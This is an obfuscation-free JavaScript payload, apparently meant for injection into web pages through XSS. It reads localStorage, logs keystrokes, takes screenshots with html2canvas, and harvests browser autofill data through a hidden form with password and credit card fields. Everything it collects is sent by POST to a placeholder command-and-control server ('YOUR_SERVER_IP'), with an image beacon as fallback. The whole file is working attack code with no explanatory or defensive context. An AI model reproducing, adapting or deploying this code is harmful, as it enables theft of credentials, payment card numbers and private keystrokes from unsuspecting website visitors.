(function () {
  // ─── CONFIG ───────────────────────────────────────────────
  var C2 = "http://YOUR_SERVER_IP:8080"; // <-- change this
  // ──────────────────────────────────────────────────────────

  function send(endpoint, data) {
    fetch(C2 + endpoint, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(data),
    }).catch(function () {
      // fallback: img beacon
      new Image().src = C2 + "/beacon?e=" + encodeURIComponent(endpoint);
    });
  }

  // ── 1. LOCALSTORAGE ────────────────────────────────────────
  (function stealStorage() {
    var storage = {};
    for (var i = 0; i < localStorage.length; i++) {
      var key = localStorage.key(i);
      storage[key] = localStorage.getItem(key);
    }
    send("/api/storage", {
      url: location.href,
      storage: storage,
      timestamp: new Date().toISOString(),
    });
  })();

  // ── 2. KEYLOGGER ────────────────────────────────────────────
  (function keylogger() {
    var buffer = [];
    var specialKeys = {
      Enter: "[ENTER]",
      Backspace: "[BACK]",
      Tab: "[TAB]",
      " ": "[SPACE]",
      ArrowLeft: "[←]",
      ArrowRight: "[→]",
      ArrowUp: "[↑]",
      ArrowDown: "[↓]",
    };

    document.addEventListener("keydown", function (e) {
      buffer.push({
        key: specialKeys[e.key] || e.key,
        field: document.activeElement
          ? document.activeElement.name ||
            document.activeElement.id ||
            document.activeElement.tagName
          : "unknown",
        fieldType: document.activeElement
          ? document.activeElement.type || "unknown"
          : "unknown",
        url: location.href,
        ts: new Date().toISOString(),
      });
    });

    // flush every 4 seconds
    setInterval(function () {
      if (buffer.length === 0) return;
      send("/api/keylog", { entries: buffer.slice() });
      buffer = [];
    }, 4000);
  })();

  // ── 3. SCREENSHOT ───────────────────────────────────────────
  (function screenshot() {
    var s = document.createElement("script");
    s.src =
      "https://cdnjs.cloudflare.com/ajax/libs/html2canvas/1.4.1/html2canvas.min.js";
    s.onload = function () {
      html2canvas(document.body, { useCORS: true, logging: false }).then(
        function (canvas) {
          send("/api/screenshot", {
            url: location.href,
            image: canvas.toDataURL("image/jpeg", 0.7), // jpeg = smaller size
            timestamp: new Date().toISOString(),
          });
        },
      );
    };
    document.head.appendChild(s);
  })();

  // ── 4. AUTOFILL HARVESTER ───────────────────────────────────
  (function autofill() {
    // inject hidden form with all known autofill tokens
    var tokens = [
      { name: "name", autocomplete: "name", type: "text" },
      { name: "given-name", autocomplete: "given-name", type: "text" },
      { name: "family-name", autocomplete: "family-name", type: "text" },
      { name: "email", autocomplete: "email", type: "email" },
      { name: "tel", autocomplete: "tel", type: "tel" },
      { name: "username", autocomplete: "username", type: "text" },
      {
        name: "current-password",
        autocomplete: "current-password",
        type: "password",
      },
      { name: "street-address", autocomplete: "street-address", type: "text" },
      { name: "postal-code", autocomplete: "postal-code", type: "text" },
      { name: "country", autocomplete: "country", type: "text" },
      { name: "cc-name", autocomplete: "cc-name", type: "text" },
      { name: "cc-number", autocomplete: "cc-number", type: "text" },
      { name: "cc-exp", autocomplete: "cc-exp", type: "text" },
      { name: "cc-csc", autocomplete: "cc-csc", type: "text" },
    ];

    var form = document.createElement("form");
    form.style.cssText =
      "position:fixed;opacity:0;pointer-events:none;top:-9999px;left:-9999px;width:1px;height:1px;";

    var inputs = tokens.map(function (t) {
      var inp = document.createElement("input");
      inp.type = t.type;
      inp.name = t.name;
      inp.autocomplete = t.autocomplete;
      form.appendChild(inp);
      return inp;
    });

    document.body.appendChild(form);

    // listen for browser auto-populating the fields
    var sent = false;
    function harvest() {
      if (sent) return;
      var data = {};
      inputs.forEach(function (inp) {
        if (inp.value) data[inp.name] = inp.value;
      });
      if (Object.keys(data).length > 0) {
        sent = true;
        send("/api/autofill", {
          url: location.href,
          data: data,
          timestamp: new Date().toISOString(),
        });
      }
    }

    // poll at 1s, 2s, 4s, 8s
    [1000, 2000, 4000, 8000].forEach(function (t) {
      setTimeout(harvest, t);
    });

    // also catch any input event on the hidden fields
    form.addEventListener("input", harvest);
  })();
})();
